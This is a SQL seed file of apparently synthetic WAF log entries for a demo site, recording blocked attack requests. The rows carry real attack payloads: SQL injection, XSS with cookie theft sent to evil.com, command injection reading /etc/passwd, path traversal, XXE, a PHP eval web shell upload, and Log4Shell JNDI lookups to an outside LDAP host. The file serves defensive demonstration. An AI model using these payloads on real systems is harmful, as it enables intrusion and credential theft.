SET NAMES utf8mb4;
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('d1572981-cf26-5477-b838-04a4b76263cb', 1, '183.195.64.12', '39433', '广州市', 'GET', 'www.miniwaf-demo.com', '/backup', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: gobuster/3.6
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796019009623);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('cdf94a00-a65b-5e97-ba05-41cf6cfdfff0', 1, '198.51.100.23', '61318', '北京市', 'GET', 'www.miniwaf-demo.com', '/.env', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1025, 'block', 0, 1796019393643);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('ed01ef8e-5c4d-5cec-b8f1-82471764b22d', 1, '113.62.210.8', '27672', '广州市', 'GET', 'www.miniwaf-demo.com', '/ping?ip=127.0.0.1;cat /etc/passwd', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 5, 4, 1005, 'block', 0, 1796019652180);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('b0f99e37-1ee2-5d03-a109-ff8222d7f137', 1, '125.118.9.77', '60403', '杭州市', 'GET', 'www.miniwaf-demo.com', '/.env', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1025, 'block', 0, 1796020173654);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('4de630ba-4204-5e91-b5b9-ec82f21f25f7', 1, '1.85.201.133', '53574', '西安市', 'GET', 'www.miniwaf-demo.com', '/search.php?kw=1''+and+1%3d1+union+select+table_name+from+information_schema.tables--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796021420358);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('0d3635e4-a0be-5d9e-a2e2-9df615dd277e', 1, '124.226.33.90', '52409', '南宁市', 'GET', 'www.miniwaf-demo.com', '/search?q=<script>alert(1)</script>', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 2, 4, 1003, 'block', 0, 1796021570917);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('ffb2d024-4256-5a90-b42a-90d67a147984', 1, '198.51.100.23', '13513', '北京市', 'GET', 'www.miniwaf-demo.com', '/api/user?id=1''+and+sleep(5)--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796022167925);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('a20f5ead-bd0c-5fbd-ba5f-07e4a80901b1', 1, '111.206.77.5', '12015', '北京市', 'GET', 'www.miniwaf-demo.com', '/.env', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1025, 'block', 0, 1796023738091);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('ec67aae4-5eaf-529c-a7cd-8af8909b1d3f', 1, '1.85.201.133', '14427', '西安市', 'GET', 'www.miniwaf-demo.com', '/read?path=..%2f..%2fwindows/win.ini', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1008, 'block', 0, 1796025153944);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('5b61604c-c4de-5e60-b756-3529b3f3fcfb', 1, '1.85.201.133', '17179', '西安市', 'GET', 'www.miniwaf-demo.com', '/search?q=<script>alert(1)</script>', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 2, 4, 1003, 'block', 0, 1796026607981);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('a9c7221b-5daa-5502-9eae-51310e8d9f05', 1, '58.246.112.30', '39916', '上海市', 'POST', 'www.miniwaf-demo.com', '/upload', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'filename=shell.php&content=<?php eval($_POST[x]);?>', '', '无响应，请求被拦截', 11, 4, 1009, 'block', 0, 1796028332243);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('8aa82553-9163-5a5f-b9c6-237ad494cb14', 1, '219.141.236.7', '31454', '北京市', 'GET', 'www.miniwaf-demo.com', '/app/../../WEB-INF/web.xml', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1025, 'block', 0, 1796029773957);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('684b5a4e-b0dd-5192-adda-7f452f2c2f97', 1, '223.104.91.7', '28900', '长沙市', 'GET', 'www.miniwaf-demo.com', '/download?file=../../etc/passwd', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1007, 'block', 0, 1796033069164);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('bd1543f2-233d-579b-a06d-3dfbce27d2a7', 1, '203.0.113.45', '45224', '上海市', 'POST', 'www.miniwaf-demo.com', '/api/xml', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '<!DOCTYPE x [<!ENTITY y SYSTEM "file:///etc/passwd">]><x>&y;</x>', '', '无响应，请求被拦截', 6, 3, 1032, 'block', 0, 1796033633801);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('7996c9ca-21b1-5ada-997c-5d06183eef11', 1, '220.181.38.148', '38353', '北京市', 'GET', 'www.miniwaf-demo.com', '/index.php?id=1', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: sqlmap/1.7.2#stable (https://sqlmap.org)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796033948836);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('7879504d-865f-5d58-aa21-f73a3a26d48e', 1, '58.246.112.30', '34848', '上海市', 'GET', 'www.miniwaf-demo.com', '/fetch?url=file:///etc/passwd', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 12, 4, 1030, 'block', 0, 1796034878939);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('6910e607-3e3e-54e5-acb7-39ef37ed4d0c', 1, '111.206.77.5', '14291', '北京市', 'GET', 'www.miniwaf-demo.com', '/api/v1/config', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Nuclei - Open-source project (github.com/projectdiscovery/nuclei)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796037749448);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('8617ee4e-a7f5-5e06-a100-52e8cb5e711c', 1, '1.202.66.118', '43111', '北京市', 'GET', 'www.miniwaf-demo.com', '/api/v1/config', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Nuclei - Open-source project (github.com/projectdiscovery/nuclei)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796037788071);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('cbad017a-0cd4-52f4-8cd0-37be7b444fa1', 1, '118.112.55.30', '43315', '成都市', 'GET', 'www.miniwaf-demo.com', '/?name=<img src=x onerror=alert(document.cookie)>', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 2, 4, 1003, 'block', 0, 1796038358765);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('9f4bae40-133d-5f66-b8f8-af07a7fcbbb3', 1, '219.141.236.7', '18940', '北京市', 'POST', 'www.miniwaf-demo.com', '/post', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'title=hi&content=<form action="//evil.com"><input name=x>', '', '', 2, 2, 1020, 'log', 200, 1796038908519);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('89a59a2e-f7f9-5891-b8ae-ef84dbc44ff4', 1, '116.226.17.88', '54875', '南京市', 'GET', 'www.miniwaf-demo.com', '/backup', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: gobuster/3.6
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796039228078);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('d5e791cd-d05f-55ba-91da-c4d796269325', 1, '1.85.201.133', '12706', '西安市', 'GET', 'www.miniwaf-demo.com', '/api/info', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
X-Api-Version: ${jndi:ldap://47.98.12.7:1389/Exploit}
X-Forwarded-For: ${jndi:ldap://47.98.12.7:1389/a}', '', '', '无响应，请求被拦截', 5, 4, 1033, 'block', 0, 1796040347986);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('5c570dae-f72c-5116-9f67-0c147bb087df', 1, '117.136.88.20', '47728', '未知', 'GET', 'www.miniwaf-demo.com', '/api/v1/config', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Nuclei - Open-source project (github.com/projectdiscovery/nuclei)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796041242050);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('ef87406a-f933-5fd9-8a15-1f34593f8b86', 1, '183.195.64.12', '25843', '广州市', 'POST', 'www.miniwaf-demo.com', '/file/upload', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'filename=cmd.jsp', '', '无响应，请求被拦截', 11, 4, 1009, 'block', 0, 1796044760398);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('45cb8d38-4d0c-5a81-bc9d-5ac8c3088f90', 1, '114.80.166.20', '37035', '上海市', 'POST', 'www.miniwaf-demo.com', '/api/xml', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '<!DOCTYPE x [<!ENTITY y SYSTEM "file:///etc/passwd">]><x>&y;</x>', '', '无响应，请求被拦截', 6, 3, 1032, 'block', 0, 1796046011854);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('44491c34-1899-5d6c-9382-ffa811e6615e', 1, '111.206.77.5', '12044', '北京市', 'GET', 'www.miniwaf-demo.com', '/?name=<img src=x onerror=alert(document.cookie)>', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 2, 4, 1003, 'block', 0, 1796046210213);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('760df98a-045c-5507-a7f8-93a1ba18f208', 1, '114.80.166.20', '39553', '上海市', 'GET', 'www.miniwaf-demo.com', '/static/../../../etc/shadow', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1025, 'block', 0, 1796050165909);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('3263cb4e-178c-5a0d-a1f5-e3fd166bc188', 1, '203.0.113.45', '31408', '上海市', 'GET', 'www.miniwaf-demo.com', '/search?q=<script>alert(1)</script>', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 2, 4, 1003, 'block', 0, 1796051302356);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('de285d59-20a3-5cc8-b019-38a6b84a74d9', 1, '1.202.66.118', '18432', '北京市', 'POST', 'www.miniwaf-demo.com', '/feedback', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', 'content=<script>fetch("//evil.com/"+document.cookie)</script>', '', '无响应，请求被拦截', 2, 4, 1004, 'block', 0, 1796052180789);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('361ac964-5a20-58d9-8e01-9a17c745f1bf', 1, '1.202.66.118', '31938', '北京市', 'GET', 'www.miniwaf-demo.com', '/backup', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: gobuster/3.6
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796052614239);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('50b2801a-46d2-50df-967d-15c39c9abda8', 1, '118.112.55.30', '40806', '成都市', 'GET', 'www.miniwaf-demo.com', '/tool?cmd=1|whoami', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 5, 4, 1005, 'block', 0, 1796053454147);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('5a5b5224-55e2-5ce0-adac-37cd01960912', 1, '1.202.66.118', '30437', '北京市', 'GET', 'www.miniwaf-demo.com', '/api/user?id=1''+and+sleep(5)--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796054843359);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('9ade4a92-0dc5-5a83-8656-4e13c17454ab', 1, '198.51.100.23', '21930', '北京市', 'GET', 'www.miniwaf-demo.com', '/api/info', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
X-Api-Version: ${jndi:ldap://47.98.12.7:1389/Exploit}
X-Forwarded-For: ${jndi:ldap://47.98.12.7:1389/a}', '', '', '无响应，请求被拦截', 5, 4, 1033, 'block', 0, 1796055237639);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('74f51060-6e07-5f8c-a2d4-46d20e0553f9', 1, '113.62.210.8', '22490', '广州市', 'GET', 'www.miniwaf-demo.com', '/api/v1/config', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Nuclei - Open-source project (github.com/projectdiscovery/nuclei)
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 9, 3, 1017, 'block', 0, 1796055361725);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('453bfb86-0aa6-5a81-ad52-b41c3e41c208', 1, '220.181.38.148', '35743', '北京市', 'GET', 'www.miniwaf-demo.com', '/index.php?id=1''+union+select+1,2,3--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 1, 4, 1001, 'block', 0, 1796057752177);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('66842d66-192c-5e45-bd1e-a16f0f1632f9', 1, '125.118.9.77', '29466', '杭州市', 'GET', 'www.miniwaf-demo.com', '/api/probe?target=192.168.1.10:8080', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '', 12, 2, 1034, 'log', 200, 1796057795129);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('182e9379-6d26-5e03-84fe-5cfbabbdcf33', 1, '122.240.33.101', '27711', '杭州市', 'GET', 'www.miniwaf-demo.com', '/search?q=<script>alert(1)</script>', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 2, 4, 1003, 'block', 0, 1796059750338);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('1dfdc9c1-4829-595f-9b50-4d116de931bb', 1, '180.163.220.41', '48267', '上海市', 'GET', 'www.miniwaf-demo.com', '/download?file=../../etc/passwd', 'Host: www.miniwaf-demo.com
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.9
', '', '', '无响应，请求被拦截', 7, 4, 1007, 'block', 0, 1796059900116);
INSERT IGNORE INTO waf_logs (log_id, site_id, source_ip, source_port, source_city, request_method, host, request_uri, request_headers, request_body, response_headers, response_body, attack_type, danger_level, rule_id, action, response_status, log_time) VALUES ('a53da7e7-3db6-5b80-abfe-c40a3ccb7e4a', 1, '118.112.55.30', '49411', '成都市', 'GET', 'www.miniwaf-demo.com', '/product.php?uid=2''+and+benchmark(5000000,sha1(1))--', 'Host: www.miniwaf-demo.com
Connection: keep-alive
